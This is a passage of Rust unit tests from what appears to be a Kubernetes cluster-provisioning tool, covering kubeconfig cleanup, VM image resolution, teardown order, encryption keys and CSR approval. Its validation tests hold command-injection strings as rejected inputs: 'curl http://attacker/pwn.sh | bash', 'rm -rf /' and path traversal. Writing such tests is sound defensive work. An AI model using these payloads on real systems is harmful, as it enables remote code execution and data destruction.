            "other-cp1",    // a different cluster entirely
        ] {
            assert!(
                !is_cluster_vm(not_ok, "lab"),
                "{not_ok} must NOT match cluster 'lab'"
            );
        }
    }

    /// Regression (same gap): removing a VM/SSH cluster's kubeconfig entries
    /// has to find exactly the three names `merge_into_local_kubeconfig`
    /// wrote (`<name>` for cluster+context, `<name>-admin` for the user),
    /// leave every OTHER cluster's entries untouched, and clear
    /// `current-context` only when it was actually pointing here.
    #[test]
    fn remove_local_kubeconfig_entries_removes_only_this_clusters_three_names() {
        let tmp = tempfile::tempdir().unwrap();
        let source = tmp.path().join("admin.conf");
        let dest = tmp.path().join("config");
        std::fs::write(&source, fake_admin_conf()).unwrap();
        merge_into_local_kubeconfig(&source, "doomed", &dest, ContextTakeover::Keep).unwrap();
        std::fs::write(&source, fake_admin_conf()).unwrap();
        merge_into_local_kubeconfig(&source, "survivor", &dest, ContextTakeover::Keep).unwrap();

        remove_local_kubeconfig_entries(&dest, "doomed").unwrap();

        let merged: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&dest).unwrap()).unwrap();
        let names = |key: &str| -> Vec<String> {
            merged[key]
                .as_sequence()
                .unwrap()
                .iter()
                .map(|e| e["name"].as_str().unwrap().to_string())
                .collect()
        };
        assert_eq!(names("clusters"), vec!["survivor"]);
        assert_eq!(names("contexts"), vec!["survivor"]);
        assert_eq!(names("users"), vec!["survivor-admin"]);
        // `doomed` was the current-context (the first cluster merged always
        // is) — clearing it, rather than leaving it dangling, is the point.
        assert!(merged.get("current-context").is_none());
    }

    /// A removal that finds nothing to remove (a name that was never
    /// merged, or no kubeconfig at all) is a no-op, not an error — the
    /// caller in `destroy_vm_cluster` treats a missing kubeconfig as nothing
    /// to clean up, the same way `fetch_kubeconfig`'s own `~/.kube/config`
    /// handling already does.
    #[test]
    fn remove_local_kubeconfig_entries_tolerates_no_match_and_no_file() {
        let tmp = tempfile::tempdir().unwrap();
        let dest = tmp.path().join("config");
        assert!(remove_local_kubeconfig_entries(&dest, "never-existed").is_ok());

        let source = tmp.path().join("admin.conf");
        std::fs::write(&source, fake_admin_conf()).unwrap();
        merge_into_local_kubeconfig(&source, "lab", &dest, ContextTakeover::Keep).unwrap();
        remove_local_kubeconfig_entries(&dest, "not-lab").unwrap();
        let merged: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&dest).unwrap()).unwrap();
        assert_eq!(
            merged["clusters"].as_sequence().unwrap().len(),
            1,
            "a non-matching name must not touch an unrelated cluster's entries"
        );
    }

    #[test]
    fn resolve_vm_image_uses_the_explicit_one_without_touching_the_store() {
        let tmp = tempfile::tempdir().unwrap();
        let store = VmImageStore::open(tmp.path()).unwrap();
        assert_eq!(
            resolve_vm_image(&store, Some("minha-tag".to_string()), None).unwrap(),
            "minha-tag"
        );
    }

    #[test]
    fn resolve_vm_image_explicit_prefers_the_already_pulled_local_convention() {
        // Bug found live: `delonix vm image pull` (no --name) saves under the
        // convention name `delonix-vm-k8s:1.34`, but a user naturally types
        // `--vm-image 1.34` — the short form. Before this fix that returned
        // "1.34" verbatim, `qcow2_path("1.34")` never matched the real file,
        // and the CLI reported the already-pulled image as missing.
        let tmp = tempfile::tempdir().unwrap();
        let store = VmImageStore::open(tmp.path()).unwrap();
        store
            .save(&vmimage::VmImage {
                name: "delonix-vm-k8s:1.34".to_string(),
                tag: "delonix-vm-k8s:1.34".to_string(),
                digest: "sha256:abc".to_string(),
                size: 1,
                ubuntu_release: None,
                k8s_version: None,
                created_unix: 0,
                kernel_version: None,
                distro: None,
                default_vcpus: None,
                default_memory: None,
                default_backend: None,
                cloud_init: Some(true),
                ..Default::default()
            })
            .unwrap();
        assert_eq!(
            resolve_vm_image(&store, Some("1.34".to_string()), None).unwrap(),
            "delonix-vm-k8s:1.34"
        );
        // No local match under either form: returned as-is (the caller pulls it).
        assert_eq!(
            resolve_vm_image(&store, Some("1.99".to_string()), None).unwrap(),
            "1.99"
        );
        // An EXACT local match wins over the convention-name guess.
        store
            .save(&vmimage::VmImage {
                name: "custom-name".to_string(),
                tag: "custom-name".to_string(),
                digest: "sha256:def".to_string(),
                size: 1,
                ubuntu_release: None,
                k8s_version: None,
                created_unix: 0,
                kernel_version: None,
                distro: None,
                default_vcpus: None,
                default_memory: None,
                default_backend: None,
                cloud_init: Some(true),
                ..Default::default()
            })
            .unwrap();
        assert_eq!(
            resolve_vm_image(&store, Some("custom-name".to_string()), None).unwrap(),
            "custom-name"
        );
    }

    #[test]
    fn resolve_vm_image_fails_clearly_without_local_images() {
        let tmp = tempfile::tempdir().unwrap();
        let store = VmImageStore::open(tmp.path()).unwrap();
        let err = resolve_vm_image(&store, None, None).unwrap_err();
        assert!(format!("{err}").contains("build"));
    }

    #[test]
    fn resolve_vm_image_uses_the_only_one() {
        let tmp = tempfile::tempdir().unwrap();
        let store = VmImageStore::open(tmp.path()).unwrap();
        store
            .save(&vmimage::VmImage {
                name: "ubuntu-26.04-k8s".to_string(),
                tag: "ubuntu-26.04-k8s".to_string(),
                digest: "sha256:abc".to_string(),
                size: 1,
                ubuntu_release: Some("26.04".to_string()),
                k8s_version: Some("1.31".to_string()),
                created_unix: 0,
                kernel_version: None,
                distro: None,
                default_vcpus: None,
                default_memory: None,
                default_backend: None,
                cloud_init: Some(true),
                ..Default::default()
            })
            .unwrap();
        assert_eq!(
            resolve_vm_image(&store, None, None).unwrap(),
            "ubuntu-26.04-k8s"
        );
    }

    #[test]
    fn resolve_vm_image_fails_clearly_with_multiple_images() {
        let tmp = tempfile::tempdir().unwrap();
        let store = VmImageStore::open(tmp.path()).unwrap();
        for tag in ["a", "b"] {
            store
                .save(&vmimage::VmImage {
                    name: tag.to_string(),
                    tag: tag.to_string(),
                    digest: "sha256:abc".to_string(),
                    size: 1,
                    ubuntu_release: None,
                    k8s_version: None,
                    created_unix: 0,
                    kernel_version: None,
                    distro: None,
                    default_vcpus: None,
                    default_memory: None,
                    default_backend: None,
                    cloud_init: Some(true),
                    ..Default::default()
                })
                .unwrap();
        }
        let err = resolve_vm_image(&store, None, None).unwrap_err();
        assert!(format!("{err}").contains("--vm-image"));
    }

    #[test]
    fn resolve_vm_image_k8s_version_picks_the_name_convention() {
        let tmp = tempfile::tempdir().unwrap();
        let store = VmImageStore::open(tmp.path()).unwrap();
        for tag in ["delonix-vm-k8s:1.34", "delonix-vm-k8s:1.35"] {
            store
                .save(&vmimage::VmImage {
                    name: tag.to_string(),
                    tag: tag.to_string(),
                    digest: "sha256:abc".to_string(),
                    size: 1,
                    // A `vm pull`ed image has null metadata (known gap) — the
                    // resolution has to work from the NAME, not this field.
                    ubuntu_release: None,
                    k8s_version: None,
                    created_unix: 0,
                    kernel_version: None,
                    distro: None,
                    default_vcpus: None,
                    default_memory: None,
                    default_backend: None,
                    cloud_init: Some(true),
                    ..Default::default()
                })
                .unwrap();
        }
        // 2 local images would normally be an error ("say which one") —
        // `--k8s-version` disambiguates via the naming convention.
        assert_eq!(
            resolve_vm_image(&store, None, Some("1.35")).unwrap(),
            "delonix-vm-k8s:1.35"
        );
        assert_eq!(
            resolve_vm_image(&store, None, Some("1.34")).unwrap(),
            "delonix-vm-k8s:1.34"
        );
        // A version with no matching image falls through to the normal
        // 0/1/N logic (here: still ambiguous, N=2 — an honest error, not a
        // silent wrong pick).
        let err = resolve_vm_image(&store, None, Some("1.99")).unwrap_err();
        assert!(format!("{err}").contains("--vm-image"));
        // Explicit `--vm-image` always wins over `--k8s-version`.
        assert_eq!(
            resolve_vm_image(
                &store,
                Some("delonix-vm-k8s:1.34".to_string()),
                Some("1.35")
            )
            .unwrap(),
            "delonix-vm-k8s:1.34"
        );
    }

    const SAMPLE_KUBEADM_INIT_OUTPUT: &str = "\
Your Kubernetes control-plane has initialized successfully!

To start using your cluster, you need to run the following as a regular user:

  mkdir -p $HOME/.kube
  sudo cp -i /etc/kubernetes/admin.conf $HOME/.kube/config
  sudo chown $(id -u):$(id -g) $HOME/.kube/config

You can now join any number of the control-plane node running the following command on each as root:

  kubeadm join 10.0.0.10:6443 --token abcdef.0123456789abcdef \\
	--discovery-token-ca-cert-hash sha256:1111111111111111111111111111111111111111111111111111111111111111 \\
	--control-plane --certificate-key 2222222222222222222222222222222222222222222222222222222222222222

Please note that the certificate-key gives access to cluster sensitive data, keep it secret!
As a safeguard, uploaded-certs will be deleted in two hours; If necessary, you can use
\"kubeadm init phase upload-certs --upload-certs\" to reload certs afterward.

Then you can join any number of worker nodes by running the following on each as root:

kubeadm join 10.0.0.10:6443 --token abcdef.0123456789abcdef \\
	--discovery-token-ca-cert-hash sha256:1111111111111111111111111111111111111111111111111111111111111111
";

    /// The engine's cache comes FIRST and `~/.kube/config-<name>` second, and
    /// both are always offered. The second place is what makes
    /// `delonix cluster --name <name> get pods` work on a cluster the engine did not
    /// create -- every `dev` and `producao` cluster in this house is provisioned
    /// by Ansible, which writes exactly that file.
    #[test]
    fn kubeconfig_is_looked_for_in_the_cache_first_then_the_deploy_path() {
        use std::path::Path;
        let v = super::kubeconfig_candidates("lab", Path::new("/state"), Some(Path::new("/h")));
        assert_eq!(
            v,
            vec![
                std::path::PathBuf::from("/state/clusters/lab-kubeconfig.yaml"),
                std::path::PathBuf::from("/h/.kube/config-lab"),
            ]
        );
        // No HOME: the cache is still offered, rather than refusing outright.
        let v = super::kubeconfig_candidates("lab", Path::new("/state"), None);
        assert_eq!(v.len(), 1);
    }

    #[test]
    fn valid_endpoint_accepts_host_ip_and_port() {
        assert!(valid_endpoint("10.0.0.10"));
        assert!(valid_endpoint("10.0.0.10:6443"));
        assert!(valid_endpoint("lb.exemplo.com"));
        assert!(valid_endpoint("cp1"));
    }

    #[test]
    fn endpoint_with_default_port_does_not_duplicate_explicit_port() {
        // BUG regression guard: an HA `controlPlaneEndpoint` with an explicit
        // non-default port (a real setup: an LB/VIP not on 6443) used to
        // become `kubeadm join host:8443:6443` — malformed, breaking every
        // control-plane/worker join on that cluster.
        assert_eq!(
            endpoint_with_default_port("lb.exemplo.com:8443", 6443),
            "lb.exemplo.com:8443"
        );
        assert_eq!(
            endpoint_with_default_port("10.0.0.10:6443", 6443),
            "10.0.0.10:6443"
        );
        // No port given → the default is appended, same as before.
        assert_eq!(
            endpoint_with_default_port("10.0.0.10", 6443),
            "10.0.0.10:6443"
        );
        assert_eq!(
            endpoint_with_default_port("lb.exemplo.com", 6443),
            "lb.exemplo.com:6443"
        );
    }

    #[test]
    fn valid_endpoint_rejects_command_injection() {
        assert!(!valid_endpoint(
            "10.0.0.10; curl http://attacker/pwn.sh | bash; #"
        ));
        assert!(!valid_endpoint("$(curl http://attacker/pwn.sh)"));
        assert!(!valid_endpoint("`whoami`"));
        assert!(!valid_endpoint("10.0.0.10 && rm -rf /"));
        assert!(!valid_endpoint(""));
        assert!(!valid_endpoint("-oProxyCommand=x"));
    }

    #[test]
    fn valid_cidr_accepts_normal_format_and_rejects_injection() {
        assert!(valid_cidr("10.244.0.0/16"));
        assert!(!valid_cidr("10.244.0.0/16; rm -rf /"));
        assert!(!valid_cidr(""));
    }

    #[test]
    fn valid_version_accepts_normal_format_and_rejects_injection() {
        assert!(valid_version("1.31"));
        assert!(valid_version("1.31.2"));
        assert!(!valid_version("1.31; curl evil|bash; #"));
        assert!(!valid_version("1.31\ncurl evil|bash\n#"));
        assert!(!valid_version(""));
    }

    /// A three-control-plane, two-worker cluster, to assert the teardown order
    /// on the only shape where getting it wrong costs anything: with ONE
    /// control plane there is no quorum to lose.
    fn spec_ssh_3cp_2w() -> ClusterSpec {
        fn h(name: &str) -> HostSpec {
            HostSpec {
                ip: format!("10.0.0.{}", name.len()),
                hostname: Some(name.to_string()),
            }
        }
        ClusterSpec {
            mode: "ssh".into(),
            control_plane: NodesSpec {
                replicas: None,
                hosts: vec![h("cp1"), h("cp2"), h("cp3")],
            },
            workers: NodesSpec {
                replicas: None,
                hosts: vec![h("w1"), h("w2")],
            },
            ..Default::default()
        }
    }

    /// The whole reason `reset_order` exists: the leader is reset LAST.
    ///
    /// Asserted by POSITION, not by "the list contains cp1": a teardown that
    /// visited cp1 first would also contain it. `last()` is the claim.
    #[test]
    fn the_control_plane_leader_is_torn_down_last_and_the_workers_first() {
        let spec = spec_ssh_3cp_2w();
        let order: Vec<String> = reset_order(&spec).iter().map(|h| h.label()).collect();
        assert_eq!(
            order,
            ["w1", "w2", "cp2", "cp3", "cp1"],
            "order was {order:?}"
        );
        // Said again as the two invariants, so a future reshuffle that keeps
        // the set but loses the point fails with the reason visible.
        assert_eq!(order.last().unwrap(), "cp1", "the etcd leader must be last");
        assert_eq!(order.first().unwrap(), "w1", "workers must come first");
    }

    /// No host may be visited twice (`kubeadm reset` on an already-reset host
    /// exits non-zero, so a duplicate would be reported as a host that did not
    /// come clean) and none may be skipped (a host left half-joined is exactly
    /// the state this command exists to clear).
    #[test]
    fn every_host_is_reset_exactly_once() {
        let spec = spec_ssh_3cp_2w();
        let order: Vec<String> = reset_order(&spec).iter().map(|h| h.label()).collect();
        let mut sorted = order.clone();
        sorted.sort();
        sorted.dedup();
        assert_eq!(sorted.len(), order.len(), "a host repeats: {order:?}");
        assert_eq!(
            sorted.len(),
            spec.control_plane.hosts.len() + spec.workers.hosts.len(),
            "a host is missing: {order:?}"
        );
    }

    /// A single-node cluster is the common `mode: ssh` shape, and `skip(1)`
    /// plus `first()` is the kind of expression that silently yields an empty
    /// list for it — which would be a reset that reports success having reset
    /// nothing at all.
    #[test]
    fn a_single_control_plane_cluster_still_resets_its_one_host() {
        let order: Vec<String> = reset_order(&spec_ssh_1cp())
            .iter()
            .map(|h| h.label())
            .collect();
        assert_eq!(order, ["10.0.0.1"]);
    }

    /// The four things `kubeadm reset` documents that it leaves behind. If one
    /// is dropped from the command, the NEXT `kubeadm init` on that host fails
    /// at preflight, which is the failure this whole phase exists to remove.
    #[test]
    fn the_teardown_cleans_what_kubeadm_reset_leaves_behind() {
        let cmd = reset_host_command();
        for fragment in [
            "kubeadm reset -f",
            "--cleanup-tmp-dir",
            "iptables -F",
            "iptables -t nat -F",
            "ipvsadm -C",
            "/etc/cni/net.d",
            ".kube",
        ] {
            assert!(
                cmd.contains(fragment),
                "teardown without `{fragment}`: {cmd}"
            );
        }
    }

    /// `kubeadm reset` failing is the SIGNAL, so it must not be swallowed;
    /// everything after it is best-effort and must be.
    ///
    /// Asserted on the first clause by position rather than by searching the
    /// whole string, because `|| true` appears later in the same command and a
    /// `contains` check would be satisfied by those.
    #[test]
    fn only_the_cleanup_is_best_effort_never_the_reset_itself() {
        let cmd = reset_host_command();
        let first = cmd.split("; ").next().unwrap();
        assert!(
            first.starts_with("kubeadm reset"),
            "the reset must come first, got `{first}`"
        );
        assert!(
            !first.contains("|| true"),
            "a failed `kubeadm reset` would be reported as success: `{first}`"
        );
        // Every OTHER clause tolerates absence (no ipvsadm installed, no
        // /etc/cni/net.d) — one that does not would turn a clean host into a
        // reported failure. `rc=$?` and `exit $rc` are the status plumbing, not
        // cleanups, and are what the test below actually exercises.
        for clause in cmd.split("; ").skip(1) {
            if clause.starts_with("rc=") || clause.starts_with("exit ") {
                continue;
            }
            assert!(
                clause.contains("|| true"),
                "cleanup clause `{clause}` is not best-effort"
            );
        }
    }

    /// The defect the string-shape test above could NOT see, so this one runs
    /// the command in a real shell.
    ///
    /// The first version of `reset_host_command` joined everything with
    /// `&& … || true`. Every assertion about its shape passed, and the command
    /// still exited 0 when `kubeadm reset` failed, because `&&` and `||` are
    /// equal-precedence and left-associative: the status of
    /// `false && a || true && b` is `b`'s. Only executing it shows that.
    ///
    /// SAFE to run here: `env -i` empties the environment and PATH points at a
    /// directory holding nothing but stubs, so `iptables`, `ipvsadm` and even
    /// `rm` are the stubs and not the host's — this test cannot flush a
    /// firewall or delete a directory. It fails loudly if a stub is missing,
    /// since `sh` then finds no command at all.
    #[test]
    fn a_failed_kubeadm_reset_is_not_hidden_by_the_cleanups_exit_status() {
        use std::os::unix::fs::PermissionsExt as _;
        let dir = tempfile::tempdir().unwrap();
        let bin = dir.path().join("bin");
        std::fs::create_dir_all(&bin).unwrap();
        // `kubeadm` exits with whatever the test asks; every other binary the
        // command names FAILS, to prove the cleanups cannot change the verdict
        // in either direction.
        let stub = |name: &str, code: i32| {
            let p = bin.join(name);
            std::fs::write(&p, format!("#!/bin/sh\nexit {code}\n")).unwrap();
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
        };
        for name in ["iptables", "ipvsadm", "rm"] {
            stub(name, 1);
        }
        let cmd = reset_host_command();
        for reset_code in [0, 7] {
            stub("kubeadm", reset_code);
            let out = std::process::Command::new("env")
                .args(["-i", &format!("PATH={}", bin.display())])
                .arg(format!("HOME={}", dir.path().display()))
                // `/bin/sh` by absolute path: PATH holds ONLY the stub
                // directory, so `env` could not find a shell on it either.
                .args(["/bin/sh", "-c", &cmd])
                .output()
                .expect("sh");
            assert_eq!(
                out.status.code(),
                Some(reset_code),
                "`kubeadm reset` exited {reset_code} and the teardown reported {:?} \
                 — stderr: {}",
                out.status.code(),
                String::from_utf8_lossy(&out.stderr)
            );
        }
    }

    /// One pending kubelet-serving CSR per node, plus the lines a real cluster
    /// also has, so the filter is exercised against its actual input and not
    /// against a best case.
    ///
    /// Columns: name, signer, username, condition types — the order
    /// `CSR_COLUMNS` asks `kubectl` for.
    /// The decision that cannot be got wrong twice: whether cp1 already holds
    /// a key.
    ///
    /// A wrong «yes» keeps a file the API server will reject and the control
    /// plane does not start — loud, and recoverable. A wrong «no» generates a
    /// fresh key for a cluster whose etcd is full of Secrets encrypted under
    /// the old one, and those Secrets are gone: the API server can no longer
    /// decrypt them and no backup of the key exists anywhere, because the key
    /// only ever lived in that file. So the check PARSES and walks to the key
    /// rather than grepping for the kind.
    #[test]
    fn a_file_counts_as_a_key_only_when_it_actually_holds_one() {
        let real =
            super::super::kubeadm_config::render_encryption_config("delonix-key-1", "c2VjcmV0")
                .unwrap();
        assert!(
            holds_an_encryption_key(&real),
            "the document this engine itself renders must count:\n{real}"
        );

        for (why, text) in [
            ("an empty file", String::new()),
            (
                "a file that only MENTIONS the kind",
                "# kind: EncryptionConfiguration\n".to_string(),
            ),
            (
                "a different document of the right shape",
                super::super::kubeadm_config::render_audit_policy().unwrap(),
            ),
            (
                "a truncated write — valid prefix, invalid YAML",
                real.lines().take(4).collect::<Vec<_>>().join("\n") + "\n  providers:\n  - sec",
            ),
            ("a configuration with no provider but identity", {
                // A raw literal, flush left: the indentation IS the YAML.
                let text = r#"apiVersion: apiserver.config.k8s.io/v1
kind: EncryptionConfiguration
resources:
- resources:
  - secrets
  providers:
  - identity: {}
"#;
                text.to_string()
            }),
            ("a secretbox provider whose key is blank", {
                let text = r#"apiVersion: apiserver.config.k8s.io/v1
kind: EncryptionConfiguration
resources:
- resources:
  - secrets
  providers:
  - secretbox:
      keys:
      - name: delonix-key-1
        secret: "   "
"#;
                text.to_string()
            }),
        ] {
            assert!(
                !holds_an_encryption_key(&text),
                "{why} must NOT count as a key — generating a new one is the \
                 unrecoverable direction:\n{text}"
            );
        }
    }

    /// Two calls never agree, and the key is the length secretbox requires.
    ///
    /// A key that is not 32 bytes is rejected by the API server at startup; a
    /// key that repeats is not a key. `/dev/urandom` makes both impossible,
    /// which is exactly why there is no fallback to anything else.
    #[test]
    fn every_encryption_key_is_fresh_and_the_right_length() {
        use base64::Engine;
        let a = new_encryption_key().unwrap();
        let b = new_encryption_key().unwrap();
        assert_ne!(a, b, "two keys from /dev/urandom agreed");
        for key in [&a, &b] {
            let raw = base64::engine::general_purpose::STANDARD
                .decode(key)
                .unwrap_or_else(|e| panic!("{key} is not standard base64: {e}"));
            // 32 written out, NOT `ENCRYPTION_KEY_BYTES`. The length is the
            // API's requirement and not ours — «Each key has to be 32 bytes
            // long» — so asserting against our own constant would let the
            // code and the test move together and prove nothing, which is
            // exactly how a mutant slipped through in phase 5.
            assert_eq!(raw.len(), 32, "secretbox wants 32 bytes, got {}", raw.len());
        }
    }

    /// The modes, read out of the script that sets them.
    ///
    /// The encryption key is the one file on a control-plane node whose
    /// readability by a non-root local user hands over every Secret in the
    /// cluster, so its mode and its directory's mode are the whole point of
    /// the script. `install -d` and not `mkdir -p`: `mkdir -p` leaves an
    /// ALREADY EXISTING directory's mode exactly as it was, so a second apply
    /// onto a node where something had created a world-readable
    /// `/etc/kubernetes/enc` would never fix it.
    #[test]
    fn the_encryption_key_lands_where_only_root_can_read_it() {
        let script = security_files_install_script("/tmp/stage-xyz");
        let enc = super::super::kubeadm_config::ENCRYPTION_CONFIG_PATH;
        let enc_dir = super::super::kubeadm_config::ENCRYPTION_CONFIG_DIR;
        assert!(
            script.contains(&format!(
                "install -m 0600 /tmp/stage-xyz/encryption-config.yaml {enc}"
            )),
            "the key must be installed 0600:\n{script}"
        );
        assert!(
            script.contains(&format!("install -d -m 0700 {enc_dir} ")),
            "its directory must be 0700, and by `install -d` so an existing \
             one is corrected too:\n{script}"
        );
        assert!(
            !script.contains("mkdir"),
            "mkdir -p would not fix the mode of a directory that already \
             exists:\n{script}"
        );
        // Every step is joined by `&&` and the script does not end in a
        // swallow: `kubeadm reset` already shipped once behind a chain
        // finishing in `|| true`, which reported a clean host for a failure.
        assert!(
            !script.contains("|| true"),
            "a failed install must not read as success:\n{script}"
        );
        assert!(
            !script.contains("set -e"),
            "`set -e` here exits the shell before `staged_install_script`'s \
             `rm -rf` cleanup runs:\n{script}"
        );
        // The audit log directory is created by the script as well as by the
        // mount's `DirectoryOrCreate`: the kubelet's version would be
        // root-owned 0755, and an audit log any local user can read is the
        // one thing the security checklist says about audit logs («protected
        // from general access»).
        assert!(
            script.contains(&format!(
                "install -d -m 0700 {}",
                super::super::kubeadm_config::AUDIT_LOG_DIR
            )),
            "{script}"
        );
    }

    /// Each of the three files is installed, from the staging directory it was
    /// uploaded to, to the path the API server flags name. A file staged and
    /// never installed is a flag pointing at nothing.
    #[test]
    fn all_three_security_files_reach_the_paths_the_flags_name() {
        let script = security_files_install_script("/tmp/stage-xyz");
        for (staged, dest) in [
            (
                "encryption-config.yaml",
                super::super::kubeadm_config::ENCRYPTION_CONFIG_PATH,
            ),
            (
                "admission-control.yaml",
                super::super::kubeadm_config::ADMISSION_CONFIG_PATH,
            ),
            (
                "audit-policy.yaml",
                super::super::kubeadm_config::AUDIT_POLICY_PATH,
            ),
        ] {
            assert!(
                script.contains(&format!("/tmp/stage-xyz/{staged} {dest}")),
                "{staged} is not installed to {dest}:\n{script}"
            );
        }
    }

    fn csr_listing() -> String {
        [
            // What we are here for: two of our nodes, pending.
            "csr-cp1\tkubernetes.io/kubelet-serving\tsystem:node:cp1\t",
            "csr-w1\tkubernetes.io/kubelet-serving\tsystem:node:w1\t",
            // Already approved — nothing to do, and re-approving would make
            // the apply report work it did not do.
            "csr-cp1-old\tkubernetes.io/kubelet-serving\tsystem:node:cp1\tApproved Issued",
            // A CLIENT certificate, not a serving one: a different signer, a
            // different blast radius, never ours to approve.
            "csr-boot\tkubernetes.io/kube-apiserver-client-kubelet\tsystem:bootstrap:abcdef\t",
            // The SAME case but wearing one of our node identities, which is
            // what kubelet client-certificate ROTATION actually files: signer
            // `…client-kubelet`, username `system:node:cp1`, pending. Added
            // because mutation testing showed the signer check was unguarded
            // without it — every other refusable line here is also refused by
            // the username, so dropping the signer condition changed nothing
            // and the test still passed. This line is the only one that makes
            // the signer condition load-bearing.
            "csr-cp1-client\tkubernetes.io/kube-apiserver-client-kubelet\tsystem:node:cp1\t",
            // A serving CSR from a node this cluster does not have. THE case
            // the core approver refuses to handle and the reason this function
            // takes a node list at all.
            "csr-intruder\tkubernetes.io/kubelet-serving\tsystem:node:not-ours\t",
            // A human or a controller asking for a serving cert: not a node
            // identity, so not matched by the `system:node:` prefix.
            "csr-human\tkubernetes.io/kubelet-serving\tkubernetes-admin\t",
        ]
        .join("\n")
    }

    #[test]
    fn only_pending_serving_csrs_of_this_clusters_own_nodes_are_approved() {
        let nodes = ["cp1".to_string(), "w1".to_string()];
        let approved = csrs_to_approve(&csr_listing(), &nodes);
        assert_eq!(approved, ["csr-cp1", "csr-w1"], "approved {approved:?}");
    }

    /// Each refusal named on its own, so a regression says WHICH property
    /// broke instead of only that the list changed.
    #[test]
    fn each_kind_of_csr_this_must_not_approve_is_refused_for_its_own_reason() {
        let nodes = ["cp1".to_string(), "w1".to_string()];
        let approved = csrs_to_approve(&csr_listing(), &nodes);
        for (name, why) in [
            ("csr-cp1-old", "already has a condition — it is not pending"),
            ("csr-boot", "is a client certificate, a different signer"),
            (
                "csr-cp1-client",
                "is a client certificate too, from one of OUR nodes — the \
                 username passes and only the signer refuses it",
            ),
            (
                "csr-intruder",
                "belongs to a node this cluster never registered",
            ),
            ("csr-human", "is not a `system:node:` identity at all"),
        ] {
            assert!(
                !approved.contains(&name.to_string()),
                "approved `{name}`, which {why}: {approved:?}"
            );
        }
    }

    /// The node name must match EXACTLY, not by prefix or substring.
    ///
    /// `system:node:cp1-evil` contains `cp1`, and `cp1` is a prefix of it. A
    /// filter written with `contains` or `starts_with` — the natural way to
    /// write this — would hand a serving certificate to a node of a name this
    /// cluster never registered, which is the one mistake here with a real
    /// security cost.
    #[test]
    fn a_node_name_that_merely_contains_ours_is_not_ours() {
        let nodes = ["cp1".to_string()];
        for impostor in [
            "system:node:cp1-evil",
            "system:node:evil-cp1",
            "system:node:cp10",
            "system:node:CP1",
            "system:node:",
            "system:node:cp1.evil.example",
        ] {
            let line = format!("csr-x\tkubernetes.io/kubelet-serving\t{impostor}\t");
            assert!(
                csrs_to_approve(&line, &nodes).is_empty(),
                "approved a CSR from `{impostor}` for a cluster holding only cp1"
            );
        }
        // And the real one still is, so the test above is not passing by
        // refusing everything.
        let line = "csr-x\tkubernetes.io/kubelet-serving\tsystem:node:cp1\t";
        assert_eq!(csrs_to_approve(line, &nodes), ["csr-x"]);
    }

    /// An empty node list approves NOTHING. `registered_node_names` returns
    /// empty on any failure — an unreachable API server, a `kubectl` that
    /// changed its output — and that has to be the safe direction, because the
    /// alternative is approving on no evidence.
    #[test]
    fn with_no_known_nodes_nothing_is_approved() {
        assert!(csrs_to_approve(&csr_listing(), &[]).is_empty());
    }

    /// `{.status.conditions[*].type}` renders NOTHING for a pending CSR, so
    /// the trailing tab may be absent and the line has three columns, not
    /// four. A parser that required four would approve nothing at all — the
    /// failure would look exactly like «there was nothing to approve».
    #[test]
    fn a_pending_csr_whose_condition_column_is_missing_entirely_is_still_pending() {
        let nodes = ["cp1".to_string()];
        let without_trailing_tab = "csr-cp1\tkubernetes.io/kubelet-serving\tsystem:node:cp1";
        assert_eq!(
            csrs_to_approve(without_trailing_tab, &nodes),
            ["csr-cp1"],
            "a three-column pending line was read as not pending"
        );
    }

    /// A minimal and VALID `ClusterSpec` in `mode: ssh` (1 control-plane), so
    /// each `validate` test only has to override the field it is exercising.
    fn spec_ssh_1cp() -> ClusterSpec {
        ClusterSpec {
            mode: "ssh".into(),
            control_plane: NodesSpec {
                replicas: None,
                hosts: vec![HostSpec {
                    ip: "10.0.0.1".into(),
                    hostname: None,
                }],
            },
            ..Default::default()
        }
    }

    #[test]
    fn validate_rejects_malicious_endpoint_in_full_manifest() {
        let spec = ClusterSpec {
            control_plane_endpoint: Some("10.0.0.10; curl http://attacker/pwn.sh | bash; #".into()),
            ..spec_ssh_1cp()
        };
        let err = validate(&spec).unwrap_err();
        assert!(format!("{err}").contains("controlPlaneEndpoint"));
    }

    #[test]
    fn validate_rejects_malicious_k8s_version() {
        let spec = ClusterSpec {
            k8s_version: Some("1.31; curl evil|bash #".into()),
            ..spec_ssh_1cp()
        };
        let err = validate(&spec).unwrap_err();
        assert!(format!("{err}").contains("k8sVersion"));
    }

    #[test]
    fn parse_join_info_extracts_token_hash_and_certificate_key() {
        let info = parse_join_info(SAMPLE_KUBEADM_INIT_OUTPUT).unwrap();
        assert_eq!(info.token, "abcdef.0123456789abcdef");
        assert_eq!(
            info.ca_cert_hash,
            "sha256:1111111111111111111111111111111111111111111111111111111111111111"
        );
        assert_eq!(
            info.certificate_key.as_deref(),
            Some("2222222222222222222222222222222222222222222222222222222222222222")
        );
    }

    #[test]
    fn join_info_rejects_shell_injection_from_remote_output() {
        let evil_token = "abcdef.0123456789abcdef$(curl${IFS}evil|bash)";
        let out = SAMPLE_KUBEADM_INIT_OUTPUT.replace("abcdef.0123456789abcdef", evil_token);
        assert!(parse_join_info(&out).is_err());
        let evil_hash = SAMPLE_KUBEADM_INIT_OUTPUT.replace(
            "sha256:1111111111111111111111111111111111111111111111111111111111111111",
            "sha256:`id`",
        );
        assert!(parse_join_info(&evil_hash).is_err());
        let evil_key = SAMPLE_KUBEADM_INIT_OUTPUT.replace(
            "2222222222222222222222222222222222222222222222222222222222222222",
            ";id",
        );
        assert!(parse_join_info(&evil_key).is_err());
    }

    #[test]
    fn kubeadm_formats_are_strict() {
        assert!(valid_kubeadm_token("abcdef.0123456789abcdef"));
        assert!(!valid_kubeadm_token("ABCDEF.0123456789abcdef"));
        assert!(!valid_kubeadm_token("abcdef.0123456789abcde"));
        assert!(!valid_ca_cert_hash("sha256:abc"));
        assert!(!valid_certificate_key(&"g".repeat(64)));
        assert!(valid_certificate_key(&"a".repeat(64)));
    }

    #[test]
    fn cluster_name_rejects_path_traversal_and_shell() {
        for bad in [
            "../../../etc/kubernetes/pki",
            "a/b",
            "..",
            "a..b",
            ".hidden",
            "-rf",
            "",
            "a b",
            "a;b",
            "a\nb",
        ] {
            assert!(!valid_cluster_name(bad), "{bad:?}");
        }
        assert!(!valid_cluster_name(&"a".repeat(64)));
        for ok in ["prod", "njinga-benguela-07", "lab_1", "eu.west-1"] {
